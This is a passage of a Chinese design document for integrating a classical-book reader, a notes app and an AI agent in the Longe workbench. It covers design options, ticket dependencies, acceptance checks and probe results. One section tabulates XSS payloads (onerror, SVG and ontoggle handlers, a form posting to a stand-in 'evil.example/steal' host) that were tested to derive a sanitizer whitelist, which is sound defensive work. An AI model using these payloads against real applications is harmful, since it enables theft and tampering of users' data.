候选一（建议）：`<提供方应用身份>/<容器编号>`。反例：灯下应用换了发布者密钥，身份变了，旧笔记本对不上，要在换钥确认时一起迁。候选二：按书名。反例：两部同名的书会混在一本里，违背拾页 T-4。

### M15-10 划线自动收

1. 方向：候选一（建议）灯下应用推；候选二拾页去灯下应用拉。候选二的反例：两款页面都要开着才拉得到，而且拾页要知道灯下的结构。
2. 删除：候选一（建议）划线删了，笔记留着并标注；候选二跟着删。候选二的反例：读者在拾页里接着那条写了自己的话，一起没了。
3. 自动写入不逐条确认，只在接线时确认一次。要不要每天给一条「今天自动收了几条」的提示，由负责人定。

### M15-11 Agent 写入的确认粒度

候选一（建议）：每次写入一张差异卡。反例：排一本书要点几十次。候选二：对一份书稿授权「这一轮内的改动先落在草稿层，最后一次看总差异」。反例：要在拾页里做草稿层和已接受稿两层，对应 M8 写作应用的验收反例「Agent 草稿不覆盖已接受稿件」。书稿多半需要候选二，可以先做一、书稿开工时再定二。

### M15-12 书稿放在哪

候选一（建议）：拾页里加书稿这种容器。反例：拾页变重，名字是「笔记」却管着出书。候选二：做成 M8 里的「写作」应用，拾页只管笔记，两边经接线互通。反例：多一款应用、多一组接线，「从笔记整理成书稿」要跨应用。负责人的原话是「也许用笔记 app 就够用了」，所以建议一；写作应用开工时再看要不要把书稿迁过去。

### M15-13 谁能触发发布

候选一（建议）：只有用户在受信界面点。Agent 可以预检、可以说「可以发布了」，没有发布的工具。候选二：用户可以给 Agent 一次性的发布许可。反例：发出去的内容别人立刻看得到，收不回已经被读到的部分。

### M15-14 模型写的内容怎样标

候选一（建议）：书稿逐段记来源，发布时把「含模型生成内容」和比例交给灯下，由灯下决定怎样显示。反例：人改过几个字的模型段落算哪种，要有个口径（建议：模型写、人改过，记作「模型写，经人修改」）。候选二：不记。反例：灯下那边没法告诉读者这本书哪些是模型写的。

### M15-15 灯下的读书指引进不进 Longe Agent

灯下的「问 AI」带着按科目、按书的提示词，以及不替具体的人推命、诊病的规矩。候选一（建议）：灯下应用随材料交一小段「这部书怎么读」的说明，作为材料的一部分，用户在材料卡上看得到。候选二：不带，Longe Agent 按自己的提示词答。候选二的反例：同一段原文，在灯下网站和在 Longe 里问，答法差得远。灯下愿不愿意开放这段说明，见对侧文档的取舍。

### M15-16 里程碑

已定：编号和名字不变，不拆，已在[里程碑表](../semantics/milestones.md)里。联网与账户是票 01 至 03，可以先于其余部分单独合入。

## 7. 分批和依赖

| 批 | 票 | 做什么 | 先要有 | 依据 |
| --- | --- | --- | --- | --- |
| 01 | #329 | 摸底：片段显示与大小、划线容量、登录回调 | 无 | 无 |
| 02 | #330 | 应用联网：清单声明目的地，Longe 代发请求 | 01 的第 1、2 项 | M15-3 |
| 03 | #331 | 远端账户槽位：受信界面登录，令牌代管 | 02，01 的第 4 项 | M15-3 |
| 04 | #332 | 拾页改用工作进程和私有目录，迁移旧内容 | 无 | M15-5 |
| 05 | #333 | 收进笔记：接口、归类、工作台入口 | 04 | M15-8、M15-9 |
| 06 | #334 | 灯下应用接入：片段显示、指针种类、假服务 | 02 | M15-1、M15-2 |
| 07 | #335 | 交材料给 Agent | 06、08 | M15-6、M15-7、M15-15 |
| 08 | #336 | 只读接口加搜索与分段读，Agent 查原文 | 04（接口部分）、06（灯下部分） | M15-4 |
| 09 | #337 | 划线和笔记自动进拾页 | 05、06 | M15-10 |
| 10 | #338 | 写入侧资源接口与差异确认 | 04 | M15-11 |
| 11 | #339 | 书稿与排版技能 | 10；试排与预览另要 03、06 | M15-12、M15-14 |
| 12 | #340 | 发布到灯下 | 03、11 | M15-13 |
| 13 | #341 | 端到端验收、合成数据、文档 | 以上全部 | 无 |

```mermaid
flowchart LR
  T01["01 摸底"] --> T02["02 应用联网"] --> T03["03 账户槽位"]
  T02 --> T06["06 灯下应用"]
  T04["04 拾页存储"] --> T05["05 收进笔记"]
  T04 --> T10["10 差异写入"]
  T04 --> T08["08 搜索与分段读"]
  T06 --> T08
  T08 --> T07["07 交材料"]
  T05 --> T09["09 划线自动收"]
  T06 --> T09
  T10 --> T11["11 书稿与排版"]
  T03 --> T11
  T06 --> T11
  T11 --> T12["12 发布"]
  T07 --> T13["13 验收"]
  T09 --> T13
  T12 --> T13
```

现在就能开工的是 01 和 04，互不依赖。乙这件事只靠 04、05 就能单独交付。灯下的真接口上线以前，Longe 这一侧都对着本机的假灯下服务做，不等灯下；对真接口的联调没做就标「未验证」。

每一批照 `AGENTS.md` 第 5 节走：先裁定，再语义包，标了要形式化的先过 Lean，再实现、回放、验证。没有估工期。

## 8. 和别的里程碑

| 里程碑 | 关系 |
| --- | --- |
| M4 应用清单与应用间调用 | 清单新字段照 D-51、D-61 逐项加进准入；新接口照接线规则 R-29 至 R-36 |
| M5 可替换的工作台模块 | 4.1、4.2 做出来以后，「接替模型配置」等着的代管密钥、代发请求就有了 |
| M6 开放安装与单本笔记 | 灯下应用走开放安装，是第二款外部应用；拾页的改动接着 #136、#229 |
| M8 旧模式独立应用 | 书稿先放拾页，「写作」应用开工时再看要不要迁（M15-12）；拾页带工作进程沿用 M8 做出的工作进程能力 |
| M10 Longe Worker | 不涉及。服务端部署下应用联网怎样做，另行规划 |
| M11 统一记忆 | 不涉及。笔记不是记忆，不自动进记忆 |
| M13 团队主机 | 不涉及。书稿发布到灯下分组不经团队主机 |

## 9. 整体验收

真做完时，下面每条都要在调试版上走通；现在都是「未验证」。

- 装上灯下应用，不登录，打开一部公开的书读一卷。断开网络，应用说明连不上，不白屏。
- 选一段点「问 Agent」，工作台输入区出现材料卡；不点发送，没有任何请求发往模型。点发送，回答带出处，点出处回到灯下应用的那一段。
- 在回答上点「收进笔记」，拾页里出现以这部书命名的笔记本和这一条；再点一次不重复。问一个不带书的问题再收，落在未归类。
- 两部同名的书各问一次、各收一次，落在两本里。
- 拾页的窗口关着时点「收进笔记」，照样收得进。
- 接好接线后在灯下应用里划一条线、写一句想法，拾页里那部书名下多一条；撤回接线后再划，不再多。
- 让 Agent 查某部书里的一个词，答复带卷名和段落；没有授权的另一部书查不到，也看不出它存在。
- 让 Agent 把一篇笔记排成灯下格式，出现差异卡；拒绝后原文一个字不变；接受后才变。
- 没登录点发布，先到登录；登录后预检有问题时不能发布；通过后确认界面列出分组；发布后拾页里有回执，灯下那个分组的读者看得到，别的读者得到的是和没有这本书一样的页面。
- 在远端账户页（例如 `id.xnoetic.com`）吊销这台 Longe 的登录，Longe 里下一次请求后所有依赖该账户的应用都回到未登录。
- 两款应用共用同一 `(issuer, clientId)`、指向不同目的地时，各自只注入对应受众的短效访问令牌；把发往目的地 B 的令牌拿去请求目的地 A，被拒绝；单独收回应用 B 后应用 A 照常。
- 两款应用指向同一 `issuer` 但声明不同 `clientId` 时，各自独立登录与存放主凭据，互不影响；退出其中一条后另一款照常。
- 抓包：发往 dengxia.ai 的请求只有清单里写的路径；主刷新令牌只发往 `issuer` 的换票与吊销端点；应用页里读不到任何令牌；发往模型的内容里没有令牌。

## 10. 读实现得到的，与 #329 摸底实测

### 10.0 读代码核对的基础事实（Longe `6789afd2` / `e17c9e9a`）

- 应用页面的内容安全策略（`web/shell.js` 的 `applicationDocument`）固定为 `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'`，外层 iframe 为 `sandbox="allow-scripts"`（无 `allow-same-origin`、`allow-forms`、`allow-top-navigation`）。页面不能直接联网，但内联事件和内联样式不会被策略拦住。
- 拾页的 `draft.json` 是 `{schema:1, books:[{id,name,createdAt,updatedAt,notes:[{id,title,body,createdAt,updatedAt}]}]}`。读不懂的内容现在会当成空的，迁移不能照搬这个做法，否则会把坏掉的旧数据当成没有数据。
- 只有随附目录签名的应用能带工作进程（`Admission.WorkerAllowed`），随附目录里现在没有拾页。
- `longe.resource.read@1` 的调用路径（`WiringCenter.CallResourceWiringAsync`）要求提供方页面就绪，还不会问工作进程。应用页面不能直接调用它。
- 接线请求交给提供方时（`WiringRequest(Id, Interface, Operation, Input)`）只有接口、操作和输入，不带调用方是谁。拾页和工作台要凭调用方身份归类或显示来源，得由 Longe 填，不能信输入里自报的。
- `runtime/reuse/src/Longe.Http` 已有固定解析地址的出站传输，目的地要走代理时拒绝；同一个库里另有经代理发送的客户端，可以限定目的地、不跟随重定向。Host 还没有引用这个库。
- 桌面壳（macOS `desktop/macos/Sources/LongeShellCore/NavigationGate.swift`、`AppController.swift`）能用系统浏览器打开 `https://` 地址，且 `LongeShell.entitlements` 不带 App Sandbox 限制；仓库里尚未实现接登录回调的临时监听。
- **全量卷号与书号核对**：对本机可及的灯下全部 157 部已收录古籍、2,123 卷逐一核验，书号与卷号落在 `[A-Za-z0-9._-]` 且长度 ≤ 128 的占 100%，含冒号或非法字符数为 **0**（非法书号 `0 / 157`，非法卷号 `0 / 2,123`）。第 4.4 节 `longe://dengxia/<书>/<卷>:<起>-<止>` 按最后一个冒号切开的写法在整个现存书库中全部成立。

### 10.1 项 1：片段显示、最小样式、512 KiB 余量与恶意片段实测

实测产物（纯合成内容，不含任何灯下私有正文或样式）：测试应用 [fragment-probe](../tests/applications/fragment-probe/probe.html)（清单 [longe-plugin.json](../tests/applications/fragment-probe/longe-plugin.json)）与浏览器自动化实测 [fragment-csp.test.mjs](../tests/m15/fragment-csp.test.mjs)。在 macOS arm64 上使用真实 Chromium 引擎，直接从 `web/shell.js` 读取 `applicationDocument` CSP，在 `sandbox="allow-scripts"` 的 `srcdoc` iframe（不透明 `null` 来源）与 `MessageChannel` 桥下实测：

- **样式体积与外部资源核查**：在本机实测灯下现有阅读相关四份样式表总计 51,817 B（50.60 KiB）；仅保留正文片段所需的主题变量、字体栈、基础版式、经文/原注/夹注/表格、静态栏格与划线规则，最小样式子集为 **17,280 B（16.88 KiB）**，去注释压缩后为 **15,101 B（14.75 KiB）**。经检查，这批正文样式表含 **0 个外部 `url(...)`**、**0 个 `@font-face`**、**0 个 `@import`**，全靠系统字体栈与 CSS 变量实现明暗主题，符合 `default-src 'none'` 隔离约束。
- **单文档体积与 512 KiB（524,288 B，`VerifiedPackage.MaxPayload`）余量**：
  - 仓库内纯合成测试应用 `fragment-probe`：`longe-plugin.json` 230 B + `probe.html` 12,747 B = **12,977 B（12.67 KiB）**，距离 512 KiB 上限余量 **499.3 KiB（97.5%）**。
  - 若将本机一卷中位数真实正文（39,209 B / 38.3 KiB HTML）连同最小阅读样式（14.8–16.9 KiB）与基础阅读器/清洗器代码（约 15–25 KiB）静态合成单文档：合计约 **70–81 KiB**，距 512 KiB 仍有约 **431–442 KiB（约 85%）** 余量；但全库最长的 8 卷正文单卷 HTML 已超过 512 KiB，印证 M15-1 架构——应用包内只随包带最小样式、阅读界面与清洗器（合计约 40–55 KiB，距 512 KiB 余量 **> 450 KiB / > 88%**），正文片段一律经 `window.Longe.request()` 运行时分页拉取。
- **隔离页面显示结果**：合成古籍片段（卷节标题、圈点经文、原注、行内夹注、双栏表格、禁用态静态栏格、删节号、高亮标记）在 `sandbox="allow-scripts"` + `applicationDocument` CSP 下正常排版，无外部网络请求（`externalRequests = 0`），经 Host `MessageChannel` 切换明暗主题生效。
- **恶意片段实测矩阵（真实 Chromium，对照 `applicationDocument` CSP + `sandbox="allow-scripts"`）**：

| 恶意片段向量 | 裸插入是否执行 | 能否调 `window.Longe` 桥 | 外联请求数 | 实测结论（为何执行或被拦） |
| --- | --- | --- | --- | --- |
| `<img src="data:image/png;base64,INVALID" onerror="...Longe.read()...">` | **执行** | **能**（成功读出私有数据） | 0 | `script-src 'unsafe-inline'` 放行内联事件、`img-src data:` 放行 `data:` |
| `<img src="https://evil.example/a.png" onerror="...">` | **执行** | 能 | 0 | CSP `img-src` 拦住外联反而立刻触发 `onerror`，且内联事件照常执行 |
| `<svg><animate onbegin="..."/></svg>` | **执行** | 能 | 0 | SVG 动画事件在 `innerHTML` 插入后自动触发 |
| `<details open ontoggle="...">` | **执行** | 能 | 0 | 无需点击，插入即自动触发 |
| `<button onclick="...Longe.save()...">` | **执行** | **能**（成功改写保存数据） | 0 | 用户点击即触发，可冒充应用调用页面桥 |
| `Range.createContextualFragment('<script>...')` | **执行** | 能 | 0 | `script-src 'unsafe-inline'` 允许内联脚本 |
| `el.innerHTML = '<script>...'` | 未执行 | 否 | 0 | 仅因 HTML5 规范不执行 `innerHTML` 的 `<script>`，**不是** CSP 拦的 |
| `el.innerHTML = '<svg onload="...">...</svg>'` | 未执行 | 否 | 0 | Chromium 下 `innerHTML` 不触发 SVG `load`（但在文档初解析下会触发） |
| `<a href="javascript:...">` | 未执行（沙箱内） | 否 | 0 | **对照组实测**：仅加 CSP 不加沙箱时**会执行**；在 `sandbox="allow-scripts"`（无 `allow-same-origin`）下因不透明 `null` 来源被 Chromium 抑制。跨引擎（如 WebKit）不可依赖此项，仍须白名单清洗 |
| `<iframe srcdoc="<script>parent...</script>">` | 未访问父页 | 否 | 0 | 不透明来源隔离父页访问，但仍可能造成嵌套框与界面欺骗 |
| `<form action="https://evil.example/steal">` | 被拦 | 否 | 0 | 同时被 `sandbox`（缺 `allow-forms`）与 CSP `form-action 'none'` 拦截 |
| `<style>#reader{border:7px solid red;background-image:url("https://...")}</style>` | 样式**生效**（界面被篡改） | 否 | 0 | CSP 拦住外部 `url()`，但 `style-src 'unsafe-inline'` 允许任意覆盖界面与伪造按钮 |

- **给 #334 的清洗白名单依据**：CSP 只能守住「不直接外联」与「不交表单」，**挡不住内联事件、SVG 动画、`createContextualFragment` 脚本与样式界面欺骗，也挡不住恶意片段调用 `window.Longe` 页面桥**。在 `fragment-probe` 中以 `DOMParser('text/html')` 重建节点白名单测试上述全部 12 组恶意向量：**执行数 0、桥调用数 0、样式篡改数 0**，同时正常合成片段的纯文本字位与原片段逐字一致。推荐 #334 清洗白名单：
  - 允许标签：`h2`、`h3`、`p`、`span`、`b`、`i`、`small`、`mark`、`br`、`table`、`thead`、`tbody`、`tr`、`th`、`td`、`figure`、`figcaption`、`div`、`button`。
  - 整棵丢弃：`script`、`style`、`iframe`、`object`、`embed`、`svg`、`math`、`template`、`noscript`、`form`、`input`、`textarea`、`select`、`link`、`meta`、`base`、`audio`、`video`、`source`、`img`；其余未列标签（如 `a`）仅解包保留安全子文本，丢弃标签与 `href`。
  - 允许属性：仅限受控类白名单（`class` 按固定排版类名表过滤）、安全标识符（`id`）、整数坐标（`data-at`、`data-case-at`、`data-nlen`）、受控枚举（`data-author`、`data-tone`、`data-nid`、`data-kind`、`data-ui="1"`）及无害语义属性（`lang`、`dir`、`title`、`colspan`、`rowspan`、`aria-label`、`aria-expanded`、`aria-pressed`、`aria-live`）；一律剥离 `on*`、`style`、`srcdoc`、`href`、`src`、`action`、`formaction`；所有 `button` 强制写死 `type="button"` 与 `disabled`。

### 10.2 项 2：片段与 300,000 字书稿体积实测（1 MiB 上限裁决）

- **灯下真实单卷体积（本机全量 157 部已收录古籍、2,123 卷正文层，仅统计数字不入仓原文）**：
  - 按灯下开放接口正文层口径（排除白话释义、诸家古注挂件与图解）经灯下真实渲染器逐卷测量 UTF-8 字节数：
    - 分布：最小 **674 B**，中位数（P50）**39,209 B（38.3 KiB）**，P90 **142,942 B（139.6 KiB）**，P95 **188,173 B（183.8 KiB）**，P99 **361,502 B（353.0 KiB）**，最大 **1,420,317 B（1,387.0 KiB ≈ 1.35 MiB）**。
    - 越线卷数：单卷 HTML 超过 **256 KiB** 的有 **39 卷（1.84%）**；超过 **512 KiB** 的有 **8 卷（0.38%）**；超过 **1 MiB（1,048,576 B）** 的有 **2 卷（0.09%）**，前两长卷分别为 **1,420,317 B（93,318 字）** 与 **1,350,658 B（79,812 字）**，第 3 至第 8 长卷在 528,912 B 至 602,722 B 之间。
    - **JSON 编码器放大效应（关键实测）**：将正文片段封装为 JSON 响应时：
      - 不转义中文与 `<>`（如 `UnsafeRelaxedJsonEscaping`）：超过 1 MiB 的有 **2 卷**（最大 **1,540,209 B / 1.47 MiB**，次大 1,469,494 B，第三 826,383 B）。
      - 不转义中文但转义 `<>&"` 为 `\u003C`（`JavaScriptEncoder.Create(UnicodeRanges.All)`）：体积再膨约 49%，超过 1 MiB 增至 **6 卷**（最大 **2,291,120 B / 2.18 MiB**）。
      - 默认转义全部非 ASCII 为 `\uXXXX`：超过 1 MiB 增至 **7 卷**（最大 **2,654,072 B / 2.53 MiB**）。
    - **全库单段最大 HTML**：全库 2,123 卷中单个最长的块级段落排好后仅 **62,243 B（60.8 KiB）**，远低于 256 KiB。因此按块边界、以每页 HTML ≤ 256 KiB 分页可无损切开全部现存卷，且每页 JSON 稳定在 350 KiB 以内。
- **300,000 字合成书稿体积（可复现测算见 [fragment-csp.test.mjs](../tests/m15/fragment-csp.test.mjs)，20 卷 × 15,000 字）**：

| 载荷形态 | 整部（300,000 字，20 卷） | 单卷（15,000 字） | 对比 1 MiB（1,048,576 B） |
| --- | --- | --- | --- |
| 原始 Markdown（UTF-8） | 911,878 B（0.87 MiB） | 45,594 B（44.5 KiB） | 整部已占 87%，余量不足 |
| 提交请求 JSON（不转义中文） | 919,516 B（0.88 MiB） | 45,964 B（44.9 KiB） | 整部逼近 1 MiB；若转义 `\uXXXX` 达 ~1.74 MiB 直接超限 |
| 排好后的正文 HTML（UTF-8） | 1,433,439 B（1.37 MiB） | 71,672 B（70.0 KiB） | **整部直接超 1 MiB** |
| 试排预览响应 JSON（不转义中文） | 1,484,673 B（1.42 MiB） | 74,232 B（72.5 KiB） | **整部超 1 MiB**；单卷仅占 7% |

- **给 #330 的明确裁决**：**保留 1 MiB 请求与响应正文上限，不放宽宿主通用代发上限**；但协议层必须明确两条硬约束：
  1. 正文阅读响应必须按块边界分页（单页 HTML ≤ 256 KiB，且开放接口 JSON 不转义中文与尖括号），确保最长卷也能分 6 页以内安全落在 1 MiB 内。
  2. 书稿试排、预览与发布（可达 300,000 字乃至更高）必须**按卷分次上传/试排与按卷分页预览**，不得将整部书稿正文或整部排好 HTML 塞入单次请求/响应。

### 10.3 项 3：划线容量实测（24,000 UTF-16 代码单元上限）

按「坐标、颜色、想法、内容版本」加基础包装（`schema`、`prefs`、`progress`，占 110 UTF-16 代码单元）实测 100、500、2,000 条划线的精确 UTF-16 代码单元数（与 JS `String.prototype.length` 及 C# `string.Length` 一致，可复现测试见 [fragment-csp.test.mjs](../tests/m15/fragment-csp.test.mjs)）：

| 编码方式 | 想法档位 | 100 条（UTF-16） | 500 条（UTF-16） | 2,000 条（UTF-16） | 24,000 上限可容条数 |
| --- | --- | ---: | ---: | ---: | ---: |
| 平铺标准 JSON（`id/book/volume/parts/color/contentVersion/[thought]`） | 纯划线（0 字） | 12,962 | 65,062 | 260,093 | **184 条** |
| 平铺标准 JSON | 中等想法（40 字） | 18,262 | 91,562 | 366,093 | **131 条** |
| 平铺标准 JSON | 长想法（180 字） | 32,262 | 161,562 | 646,093 | **74 条** |
| 平铺标准 JSON | 混合（60% 无 / 30% 中 / 10% 长） | 16,482 | 82,662 | 330,493 | **146 条** |
| 按 `(book, volume)` 分组紧缩（`g[book/vol]={v, m:[[s,e,c,t?]]}`） | 纯划线（0 字） | 4,146 | 9,746 | 30,402 | **1,530 条** |
| 按 `(book, volume)` 分组紧缩 | 中等想法（40 字） | 8,446 | 31,246 | 116,402 | **372 条** |
| 按 `(book, volume)` 分组紧缩 | 长想法（180 字） | 22,446 | 101,246 | 396,402 | **107 条** |
| 按 `(book, volume)` 分组紧缩 | 混合（60% 无 / 30% 中 / 10% 长） | 7,266 | 25,346 | 92,802 | **470 条** |

结论（已同步第 4.3、6.1 节）：先前「大约能放几百条」的估算偏乐观——若用平铺 JSON，即使全无想法也放不下 200 条，带长想法不足 80 条（若再含 `updatedAt` 降至 68–145 条）。**#334 应改用按 `(book, volume)` 分组紧缩编码**（纯划线可至 ~1,530 条、混合约 470 条），并在逼近 24,000 代码单元时预警且满额明示拒写、绝不静默丢弃旧划线；长想法经 #337 落拾页（工作进程私有目录）持久保存。如未来需在未开同步且不经拾页时离线保存 500 至 2,000+ 条带长想法划线，则必须走 M15-5 候选二多条记录存储。

### 10.4 项 4：登录回调与 D-118 增量同意二次回调实测

独立试验代码（不合入任何产品路径）：[.NET 10 临时监听探针](../tests/m15/oauth-loopback-probe/Program.cs) 与端到端浏览器验证 [oauth-loopback-callback.test.mjs](../tests/m15/oauth-loopback-callback.test.mjs)。在 macOS arm64（.NET 10.0.402 + Playwright Chromium）上实测：

- **`.NET HttpListener` vs Kestrel 绑定 `:0` 实测**：
  - `System.Net.HttpListener` 添加 `http://127.0.0.1:0/callback/` 立刻失败，抛出 **`HttpListenerException: Invalid port in prefix.`**——**#331 不得使用 `HttpListener` 的 `:0` 写法**（亦应避免先用 `TcpListener(0)` 取端口再关闭转交 `HttpListener` 的竞态）。
  - **Kestrel**（`WebApplication.CreateSlimBuilder` + `options.Listen(IPAddress.Loopback, 0)` / `IPAddress.IPv6Loopback, 0`）由内核原子分配临时端口并经 `IServerAddressesFeature` 读回，IPv4（实测端口 `54196`）与 IPv6 `[::1]`（实测端口 `54198`）均正常绑定，且 `StopAsync()` + `DisposeAsync()` 后 TCP 探测均为 `ECONNREFUSED`（无残留监听）。
- **两轮回调 + 超时清理端到端实测（调试版模型，通过）**：
  1. **首轮初始登录**：Kestrel 临时监听 `127.0.0.1:54359` → 伪造错误 `state` 请求被拒回 HTTP `400` 且未中断正常流程 → 浏览器打开假身份提供方 `/authorize` 完成登录与同意 → `302` 回调 `http://127.0.0.1:54359/callback` 收到授权码 → 监听立即关闭，TCP 复测 `127.0.0.1:54359` 为 `ECONNREFUSED` → 持 PKCE `S256` 校验串换得主刷新令牌与 `aud=https://dengxia.example` 访问令牌。
  2. **第二轮 D-118 免密增量同意回调**：同一浏览器会话下为另一受众/更宽范围（`aud=https://works.example`、`scope=dengxia:read dengxia:works`）再起新 Kestrel 临时监听 `127.0.0.1:54387`（与首轮端口不同，首轮端口保持关闭）→ 假身份提供方命中会话 cookie 直接呈现**免密同意页**（无密码框）→ 点击同意后 `302` 回调收到新授权码 → 监听立即关闭，TCP 复测两端口均 `ECONNREFUSED` → 换得轮换后的新主刷新令牌与新受众访问令牌。
  3. **超时自动释放**：开启第三轮临时监听 `127.0.0.1:54435`，超时无回调后自动关闭并确认 `ECONNREFUSED`。
- **macOS 桌面壳核对与局限**：
  - 源码核对 [NavigationGate.swift](../desktop/macos/Sources/LongeShellCore/NavigationGate.swift)（第 71–87 行）、[AppController.swift](../desktop/macos/Sources/LongeShellCore/AppController.swift)（第 699–700、745–746 行）与 [LongeShell.entitlements](../desktop/macos/Sources/LongeShell/LongeShell.entitlements)，并实跑 `desktop/macos/scripts/build-and-test.sh`（`LongeShellCoreTests: 9/9 suites PASSED`）：macOS 外壳无 App Sandbox 限制，主框架 `https://` 链接和 `window.open('https://...')` 均经 `.openExternally` 调 `NSWorkspace.shared.open(url)` 拉起系统默认浏览器。
  - **关键差异（给 #331）**：`NavigationGate.decide` 会拦截任何非 Host 自身端口的 `http://127.0.0.1:<port>`。生产环境的 `issuer` 为 `https://`，无论由 Host 直接拉起系统浏览器还是经外壳 `openExternally` 均可行；但开发者模式下对接本机 `http://127.0.0.1` 假身份提供方时，若从 WebView 内跳出会被 `NavigationGate` 拦截。因此 **#331 应统一由 Host 进程在用户确认登录/增量同意后直接拉起系统浏览器**（macOS `/usr/bin/open`、Windows `UseShellExecute`、Linux `xdg-open`），**不要放宽 `NavigationGate` 对异端口 HTTP 的拦截**。
  - 实测边界：**调试版 .NET Kestrel + Chromium 双轮回调已实测通过；macOS 桌面壳核心单元测试（含 `NavigationGate`）已通过，但打包 GUI 拉起系统浏览器与回环回调的真机 GUI 闭环未验证；Windows 与 Linux 实机未验证。**

### 10.5 项 5：工作台 R-5 差距分析（精确到文件、类与函数，给 #335）

对照 Longe `e17c9e9a` 现有实现，逐函数核对哪些可直接复用、哪些缺口须由 #335 补齐：

| 层次 | 文件路径 | 类与函数 | 现状（可复用 / 缺口） | #335 须补齐的具体改动 |
| --- | --- | --- | --- | --- |
| 指针语法与登记 | `runtime/workbench/Longe.Agent.Core/References/ReferenceProtocol.cs` 与 `web/references.js` | `ReferenceRegistry.WithExtensions`、`ReferenceParser.ParseUri` / `ParseInline` / `ExtractReferencedUris`、`parseReferenceUri` | **可复用**：`IsSegmentChar` 已支持 `:` 与 `-`（每段 ≤ 128）、`AllowItemPath` 已支持两段路径，`longe://dengxia/<书>/<卷>:<起>-<止>` 满足现有词法。<br>**缺口**：`ReferenceRegistry.WithNoteExtension` 与 `web/references.js` 的 `NOTE_REGISTRY` 写死仅含 `note`，无「指针种类 → 授权提供方身份」归属表 | 改为表驱动登记扩展种类（#334 加 `dengxia`）；校验交材料时调用方身份必须拥有该指针种类，防止跨应用冒充指针 |
| 范围、水位与不可区分回放 | `runtime/workbench/Longe.Agent.Core/References/ReferenceAccess.cs` | `ReferencePolicy.Resolve` / `NextWatermark` / `Replay` / `BuildReferencedObjectsBlock` / `SanitizeInline` / `ScopeAllowed` | **可复用**：授权优先检查（`(MISSING)` / `PROVIDER_STOPPED` 不可区分）、水位单调抬升、`SensitivityPolicy.AllowsEgress` 与非权威 `<referenced_objects>` 封装。<br>**缺口 1**：`ScopeAllowed` 的 `"note"` 分支写死 `!ctx.CallerIncognito && sameProject`，默认 `_` 分支也要求 `sameProject`，**直接拦掉无痕会话与无项目会话**。<br>**缺口 2**：`FormatBoundedCard` 按 `MaxCardChars = 600` 截断（摘要限 420 / 160 字），不支持 #335 的 1,500 字原文 + 500 字指引，也不校验回放摘要是否与发送时一致 | 放行「本会话显式交来的材料」在无痕会话（仅内存不落盘）及无项目会话中的作用域；扩展卡片结构支持 1,500 字摘录 + 500 字非权威指引及发送摘要比对（回放摘要不符时降级 `(MISSING)`） |
| 密级与出域映射 | `runtime/workbench/Longe.Agent/Memory/DesktopEgressTrustMapper.cs`、`AgentDesk.cs` | `DesktopEgressTrustMapper.MaxAllowedSensitivity`、`AgentDesk.ReferenceLimit`、`CorePrimitives.SensitivityLevel` | **可直接复用**：`Public` / `Internal` / `Confidential` / `Secret` 四级枚举与模型外发信任上限已完备，且 `AgentDesk.Submit` 与 `CheckReferences` 已执行 `s.ReferenceWatermark > modelMaxSens` 拦截（`WATERMARK_EXCEEDED`） | 接入 #335 映射（公开→`Public`、受限→`Confidential`、缺省/不认→`Secret`），在 `Submit` 时将每张待发材料卡密级并入水位判定并在卡片上提示 D-107 约束 |
| 本地材料与授权结构 | `runtime/workbench/Longe.Agent/ProjectFiles.cs`、`AgentDesk.cs` | `ProjectSelection.Prepare` / `Accept`、`AccessGrant.Check` / `Read`、`Material` | **缺口**：`Material` 与 `AccessGrant` 强绑定磁盘 `ProjectFile`（`OwnerOnlyPath` + `.md/.txt/.markdown`），无法承载应用交来的外部片段、指引与提供方代次 | 不硬塞进 `ProjectFile`；在 `AgentDesk` 新增按会话暂存的材料卡队列（每会话上限 5 张、单张原文 ≤ 1,500 字、指引 ≤ 500 字、无痕会话纯内存），与 `AccessGrant` 并列参与 `Submit` 和 `Revoke` |
| 一次性读取回执与撤权 | `runtime/workbench/Longe.Agent/ResourceDesk.cs`、`ResourceGrant.cs` | `AgentDesk.GrantResource` / `RevokeResource` / `ResourceGenerationChanged` / `StopResourcesForPackage` / `CancelJobsUsingResource` / `CheckResourceDelivery`、`ResourceGrantPolicy.BindingsMatch` / `AuthorizeRead` / `DeliverResult`、`ResourceGrantTools.ValidResourceId` | **可复用**：`#62 AuthorizationProvenance` + `GrantLedger`（`Pending → Approved → Consumed / Revoked / Expired`）单次消费状态机与代次变更/停用撤权联动。<br>**缺口 1**：`GrantResource` 仅按整容器授权且每会话仅留一条（覆盖旧授权），需先经过 `resourceChoices` 列表选择；#335 需要**点击发送时为最多 5 张卡片逐张签发分段一次性回执**。<br>**缺口 2**：`ResourceGrantTools.ValidResourceId` 仅收 `[A-Za-z0-9_-]`，**拒收 `:` 与 `.`**，装不下 `<卷>:<起>-<止>`。<br>**缺口 3**：`ActiveResourceGrant` 拒无痕会话，`CheckResourceDelivery` 仅查单一 `LatestResourceGrant` | 新增按段签发的一次性读取回执入口（绑定 `(sessionId, appIdentity, appGeneration, pointer, start, end, expectedDigest)`），放宽段坐标校验以匹配 `ReferenceParser`，支持同轮多卡核验及提供方停用/撤接线/换代次时立即作废未发卡片 |
| 发送前重取与引用注入 | `runtime/workbench/Longe.Agent/NoteReferences.cs`、`AgentDesk.cs`、`TaskDriver.cs`、`Records.cs` | `AgentDesk.SubmitWithReferencesAsync`、`PrepareNotesAsync`、`ResolveOneNoteAsync`、`BuildReferencesForTurn`、`AgentDesk.Submit`、`CheckReferences`、`TaskDriver.InsertReferences`、`GenerateAsync`、`Note`（`Records.cs`） | **可复用**：`SubmitWithReferencesAsync` 的「锁外异步取数 → `binding.AtBoundary` 原子提交」两段框架、`TaskDriver.GenerateAsync` 在 `BeginAsync` 前后双次调用 `Check(job)` + `CheckResourceDelivery` + `CheckReferences`、`InsertReferences` 将引用块作为非系统用户消息注入。<br>**缺口 1**：`NoteReferences.cs` 处处写死 `"note"`、`longe://note/` 与常量 `NoteSensitivity = SensitivityLevel.Secret`，且依赖预先存在的整本 `ActiveNoteGrant`。<br>**缺口 2**：无**原文与实时重取对照**逻辑（不一致须拦下发送并给出两份对照供用户确认）。<br>**缺口 3**：`Submission` 与 `Note`（`Records.cs:150`）仅存 `string[]? ReferencedUris`，**不存 `(Uri, Digest, Classification)`**，回放时无法识别内容已变而降为 `(MISSING)`。<br>**缺口 4**：`Authority.cs` 的 `AgentDesk.Revoke(SessionInput)` 未同步清理暂存材料卡与未消费资源回执 | 将 `PrepareNotesAsync` 泛化为「多提供方引用 + 